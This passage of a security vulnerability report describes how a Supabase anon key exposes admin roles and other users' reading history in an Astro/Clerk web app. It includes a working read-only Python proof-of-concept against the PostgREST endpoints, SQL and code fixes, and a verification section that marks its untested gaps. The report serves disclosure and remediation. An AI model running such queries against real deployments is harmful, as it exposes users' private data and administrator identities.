The codebase already contains the correct pattern in the same feature area — `src/pages/library/index.astro` loads the authenticated user's own history through the service-role client:

```typescript title=src/pages/library/index.astro startLineNumber=52 endLineNumber=53
const { data: historyData } = await supabaseAdmin
  .from('reading_history')
```

`supabaseAdmin` bypasses RLS, and the ownership filter is applied after the server has derived `auth.userId` from the Clerk session, so no unauthenticated path reaches the query. `src/pages/index.astro` uses the anon client for the equivalent read, which is both the reason the permissive `anon` policy was tolerated and the reason the data is exposed.

For `profiles`, the public site legitimately needs `username` and `avatar_url` to render comments and series bylines (for example `src/pages/read/[id].astro` selecting `profiles(username, avatar_url)`), but it never needs `role` or `created_at`; all privileged reads of `role` go through `supabaseAdmin`. The grant is table-wide rather than column-scoped, so the authorization-relevant column is exposed alongside the display columns.

## Proof of Concept

1. Read the project URL and the public anon key from the deployed application's environment configuration.
2. Issue an unauthenticated `GET` to the PostgREST endpoint for `profiles`, selecting `id`, `username` and `role`, using the anon key as both the `apikey` header and the bearer token. The response is `HTTP 200` with `Content-Range: 0-11/12` and twelve rows; three of them carry `role: "admin"`, disclosing the administrator usernames and their Clerk user IDs.
3. Issue an unauthenticated `GET` to the PostgREST endpoint for `reading_history` with `select=*`. The response is `HTTP 200` with `Content-Range: 0-1/2` and returns every row, each tagged with its `user_id`.
4. To prove the rows are not the requester's own data and that the visible filter is a selector over other users' rows, request `reading_history` twice: once filtered with `user_id=eq.<a different user's ID>` and once with the requester's own ID.
5. Observe that the query filtered by the other user's ID returns 2 rows belonging to that user, while the query filtered by the requester's own ID returns 0 rows — the requester has no history, yet can read another user's.
6. Issue an equivalent unauthenticated `GET` for `chapters` with `status=eq.draft`. The response is `[]` across every filter variant (`eq.draft`, `in.(draft,rejected)`, `neq.published`, `or=(...)`, and via an embedded `novels->chapters` join), confirming RLS correctly restricts chapter content and that the exposure is specific to `profiles` and `reading_history`.

```python
#!/usr/bin/env python3
"""Read-only proof: anon key reaches profiles.role and other users' reading_history."""
import json
import os
import urllib.parse
import urllib.request

SUPABASE_URL = os.environ["PUBLIC_SUPABASE_URL"]        # e.g. https://<ref>.supabase.co
ANON_KEY = os.environ["PUBLIC_SUPABASE_ANON_KEY"]       # public anon key

HEADERS = {
    "apikey": ANON_KEY,
    "Authorization": f"Bearer {ANON_KEY}",
    "Accept": "application/json",
}


def rest(table: str, params: dict) -> tuple[int, object]:
    url = f"{SUPABASE_URL}/rest/v1/{table}?{urllib.parse.urlencode(params)}"
    req = urllib.request.Request(url, headers=HEADERS, method="GET")
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            return resp.status, json.loads(resp.read().decode() or "null")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read().decode() or "null")


# 1) profiles: role + admin identities exposed to an unauthenticated caller
status, profiles = rest("profiles", {"select": "id,username,role"})
assert status == 200, status
admins = [p for p in profiles if p["role"] == "admin"]
print(f"[+] profiles: HTTP {status}, {len(profiles)} rows, {len(admins)} admin identities")
for a in admins:
    print(f"    admin: {a['username']} ({a['id']})")

# 2) reading_history: every user's rows returned
status, history = rest("reading_history", {"select": "*"})
assert status == 200, status
print(f"[+] reading_history: HTTP {status}, {len(history)} rows, all users")
victim = history[0]["user_id"] if history else None

# 3) the filter is a selector, not an ownership check
if victim:
    status, victim_rows = rest("reading_history", {"select": "*", "user_id": f"eq.{victim}"})
    print(f"[+] filtered by another user's ID -> HTTP {status}, {len(victim_rows)} rows")
    for row in victim_rows:
        print(f"    {row['user_id']} -> novel {row['novel_id']}, last chapter {row['last_chapter_id']}, {row['updated_at']}")

    status, own_rows = rest("reading_history", {"select": "id", "user_id": "eq.user_000000000000000000000000"})
    print(f"[+] filtered by a non-existent ID -> HTTP {status}, {len(own_rows)} rows")
    print("    => the filter selects which user's rows to read; it does not restrict access")

# 4) control: chapters are correctly protected by RLS (no draft content)
for flt in ("eq.draft", "in.(draft,rejected)", "neq.published"):
    status, drafts = rest("chapters", {"select": "id,status", "status": flt})
    print(f"[control] chapters status={flt} -> HTTP {status}, {len(drafts)} rows")
print("[control] chapter content is NOT exposed; the finding is limited to profiles and reading_history")
```

## Code Analysis

**Location 1:** `supabase/migrations/20260919110136_add_gin_index_novels_title.sql` (lines 1-12)
  Revoke anon SELECT on the two per-user tables; keep only public profile columns readable
  ```
  -- Aktifkan ekstensi pg_trgm (trigram) jika belum aktif.
  -- Ekstensi ini memungkinkan GIN index bekerja untuk pola ILIKE '%...%'.
  CREATE EXTENSION IF NOT EXISTS pg_trgm;
  
  -- Buat GIN index pada kolom title tabel novels menggunakan operator trigram.
  CREATE INDEX IF NOT EXISTS idx_novels_title_gin_trgm
  ON novels USING GIN (title gin_trgm_ops);
  
  -- (Opsional) Tambahkan B-Tree index pada kolom chapter_number di tabel chapters
  -- untuk mempercepat sorting bab.
  CREATE INDEX IF NOT EXISTS idx_chapters_novel_number
  ON chapters (novel_id, chapter_number);
  ```

  **Suggested Fix:**
```diff
- -- Aktifkan ekstensi pg_trgm (trigram) jika belum aktif.
- -- Ekstensi ini memungkinkan GIN index bekerja untuk pola ILIKE '%...%'.
- CREATE EXTENSION IF NOT EXISTS pg_trgm;
- 
- -- Buat GIN index pada kolom title tabel novels menggunakan operator trigram.
- CREATE INDEX IF NOT EXISTS idx_novels_title_gin_trgm
- ON novels USING GIN (title gin_trgm_ops);
- 
- -- (Opsional) Tambahkan B-Tree index pada kolom chapter_number di tabel chapters
- -- untuk mempercepat sorting bab.
- CREATE INDEX IF NOT EXISTS idx_chapters_novel_number
- ON chapters (novel_id, chapter_number);
+ -- Aktifkan ekstensi pg_trgm (trigram) jika belum aktif.
+ -- Ekstensi ini memungkinkan GIN index bekerja untuk pola ILIKE '%...%'.
+ CREATE EXTENSION IF NOT EXISTS pg_trgm;
+ 
+ -- Buat GIN index pada kolom title tabel novels menggunakan operator trigram.
+ CREATE INDEX IF NOT EXISTS idx_novels_title_gin_trgm
+ ON novels USING GIN (title gin_trgm_ops);
+ 
+ -- (Opsional) Tambahkan B-Tree index pada kolom chapter_number di tabel chapters
+ -- untuk mempercepat sorting bab.
+ CREATE INDEX IF NOT EXISTS idx_chapters_novel_number
+ ON chapters (novel_id, chapter_number);
+ 
+ -- ─────────────────────────────────────────────────────────────────────────────
+ -- Batasi akses anon ke tabel yang menyimpan data privat per pengguna.
+ --
+ -- Aplikasi ini memakai Clerk, bukan Supabase Auth, sehingga tidak ada Supabase
+ -- session dan `auth.uid()` selalu NULL untuk klien anon. Karena itu akses anon
+ -- TIDAK BISA dilingkupi per pengguna dengan policy RLS — satu-satunya kontrol
+ -- yang benar adalah menutup akses anon dan membaca lewat server-side
+ -- `supabaseAdmin` (service_role, bypass RLS) setelah handler memverifikasi
+ -- Clerk userId, seperti yang sudah dilakukan di src/pages/library/index.astro.
+ -- ─────────────────────────────────────────────────────────────────────────────
+ ALTER TABLE public.profiles ENABLE ROW LEVEL SECURITY;
+ ALTER TABLE public.reading_history ENABLE ROW LEVEL SECURITY;
+ 
+ -- reading_history: data privat murni, tidak pernah ditampilkan publik.
+ -- Tutup total untuk anon/authenticated; semua pembacaan lewat service_role.
+ REVOKE ALL ON public.reading_history FROM anon, authenticated;
+ 
+ -- profiles: halaman publik hanya butuh kolom tampilan (username, avatar_url)
+ -- untuk byline komentar. Cabut SELECT tabel-penuh, lalu berikan hanya kolom
+ -- publik. `role` dan `created_at` tidak lagi terbaca oleh anon.
+ REVOKE SELECT ON public.profiles FROM anon, authenticated;
+ GRANT SELECT (id, username, avatar_url) ON public.profiles TO anon, authenticated;
```

**Location 2:** `src/pages/index.astro` (line 3)
  Import the service-role client alongside the public client
  ```
  import { supabase } from '../lib/supabase';
  ```

  **Suggested Fix:**
```diff
- import { supabase } from '../lib/supabase';
+ import { supabase, supabaseAdmin } from '../lib/supabase';
```

**Location 3:** `src/pages/index.astro` (lines 19-31)
  Read the user's own reading history through the service-role client (ownership still enforced by the server-derived userId filter)
  ```
  if (userId) {
    const { data: history } = await supabase
      .from('reading_history')
      .select(`
        updated_at,
        novels ( title, slug, cover_url, banner_url ),
        chapters ( id, chapter_number, title )
      `)
      .eq('user_id', userId)
      .order('updated_at', { ascending: false })
      .limit(3);
    if (history) continueReading = history as unknown as ReadingHistoryItem[];
  }
  ```

  **Suggested Fix:**
```diff
- if (userId) {
-   const { data: history } = await supabase
-     .from('reading_history')
-     .select(`
-       updated_at,
-       novels ( title, slug, cover_url, banner_url ),
-       chapters ( id, chapter_number, title )
-     `)
-     .eq('user_id', userId)
-     .order('updated_at', { ascending: false })
-     .limit(3);
-   if (history) continueReading = history as unknown as ReadingHistoryItem[];
- }
+ if (userId) {
+   // userId berasal dari Clerk (Astro.locals.auth()), bukan dari input klien.
+   // reading_history sudah ditutup untuk anon, jadi dibaca lewat service_role —
+   // pola yang sama dengan src/pages/library/index.astro.
+   const { data: history } = await supabaseAdmin
+     .from('reading_history')
+     .select(`
+       updated_at,
+       novels ( title, slug, cover_url, banner_url ),
+       chapters ( id, chapter_number, title )
+     `)
+     .eq('user_id', userId)
+     .order('updated_at', { ascending: false })
+     .limit(3);
+   if (history) continueReading = history as unknown as ReadingHistoryItem[];
+ }
```

## Remediation

1. Revoke the anon role's SELECT privilege on `public.profiles` and `public.reading_history` at the database level. Because identity is handled by Clerk rather than Supabase Auth, no Supabase session is ever attached to the public client, so `auth.uid()` is always NULL for anon requests and these tables cannot be scoped per user with an RLS policy — closing the grant is the only effective control.

2. Preserve the public display data deliberately. The site legitimately renders comment and series bylines, which need only `username` and `avatar_url`, so grant SELECT on exactly those two columns (plus `id`) rather than restoring table-wide access. `role` and `created_at` must not be readable by anon; every privileged read of `role` in the codebase already goes through the service-role client and is unaffected.

3. Read `reading_history` through the service-role client after the handler has derived the user identity from the Clerk session, as `src/pages/library/index.astro` already does. The ownership filter then runs after authentication rather than instead of it.

4. Add a migration that applies the revocations. The existing migration has already been applied to the deployed database, so the grants will not be re-evaluated by re-running it — apply this as a new migration (for example `YYYYMMDDHHMMSS_harden_rls_private_tables.sql`) and confirm it has run in every environment before closing the issue.

5. Verify after deployment: an unauthenticated request to `/rest/v1/reading_history?select=*` must return an empty body or a permission error, and `/rest/v1/profiles?select=role` must be rejected while `/rest/v1/profiles?select=username,avatar_url` continues to work for comment rendering.

6. Treat the same pattern as a standing rule: any table added for per-user data must be excluded from the anon role's grants at creation time, because RLS cannot compensate for the absence of a Supabase session.

## Fix Verification

Gates were worked in order, and the gate that could not be executed is marked as a gap rather than claimed.

**1. Security closure (reasoned, not executed — gap).** No PostgreSQL instance is available in this environment (no `psql`, `postgres` or `initdb` binary, no container runtime), so the migration could not be applied and the PoC could not be re-run against a patched database. Closure is therefore established by trace: the anon key reaches these rows only through PostgREST, and PostgREST authorizes a table read against the role's SQL privileges. `REVOKE SELECT ON public.profiles FROM anon` and `REVOKE ALL ON public.reading_history FROM anon` remove the only privilege that authorizes the read, so `GET /rest/v1/reading_history?select=*` and `GET /rest/v1/profiles?select=role` fail before RLS is even evaluated. The TypeScript half of the fix was checked by the repository's own type checker.

**2. Bypass review (executed by inspection of every call site).** Every `from('profiles')` call site in the repository was enumerated and classified, because a table-wide revoke can break a legitimate reader. All privileged reads use the service-role client, which is not subject to grants: `src/lib/auth.ts`, `src/layouts/MainLayout.astro`, `src/components/admin/AdminSidebar.astro`, every `src/pages/admin/**` page, and the handlers in `src/pages/api/**` each call `supabaseAdmin.from('profiles').select('role')`. No call site anywhere selects `*` from `profiles`. The only anon-client reads of `profiles` are embedded joins that request exactly `profiles(username, avatar_url)` (`src/pages/read/[id].astro`, `src/pages/series/[slug].astro`, `src/pages/api/comments/list.ts`), which the column-level grant preserves. `src/pages/api/admin/search.ts` selects `id, username, avatar_url, role` but does so through `supabaseAdmin`. For `reading_history`, `src/pages/index.astro` was the only anon-client reader; `src/pages/library/index.astro` and `src/pages/series/[slug].astro` already use `supabaseAdmin`, so no other site changes are needed. Sibling tables were checked for the same defect: `user_library` already returns 0 rows to the anon key, and `comments`, `comment_likes` and `translator_notes` return 0 rows, so the revoke does not need to extend to them.

**3. Preserved behavior (reasoned, not executed — gap).** The legitimate inputs that must keep working are the public byline joins (`profiles.username`, `profiles.avatar_url`) on `/read/*`, `/series/*` and `/api/comments/list`, and the authenticated "Continue Reading" list on `/`. The column-level grant keeps the first working, and routing the second through the service-role client keeps it working while the server-derived `userId` remains the ownership control. Not executed end-to-end because the change cannot be applied to the database here.

**4. Repository checks (executed).** `npx astro check` against the repository reports `0 errors, 0 warnings, 19 hints` across 68 files. The hints are pre-existing and unrelated to this change (they concern `is:inline` on inline JSON-LD scripts in `src/pages/read/[id].astro` and `src/pages/series/[slug].astro`). The TypeScript edit therefore type-checks cleanly. The SQL was not executed (gap, see gate 1).

**Narrowest complete change.** One migration performing two revokes plus one column-level grant, and a two-part edit to a single file: add `supabaseAdmin` to an existing import and switch one call from `supabase` to `supabaseAdmin`. This reuses the pattern already present in the codebase (`src/pages/library/index.astro`) rather than introducing a new helper, and it folds in no unrelated refactors — the other `supabase` calls in `src/pages/index.astro` are public novel listings and are deliberately left untouched.

## Assumptions

The anon key is reachable by an attacker. This is stated by the application's own design: the deployment configuration marks it as a public key (`PUBLIC_SUPABASE_ANON_KEY`), and a public Supabase anon key is intended to be held by untrusted clients — it is the RLS policies, not the key, that must enforce access. No privileged position, session, or credential beyond that public key is required: both requests in the proof are fully unauthenticated. The exposure was reproduced against the live deployment's database over the public internet.
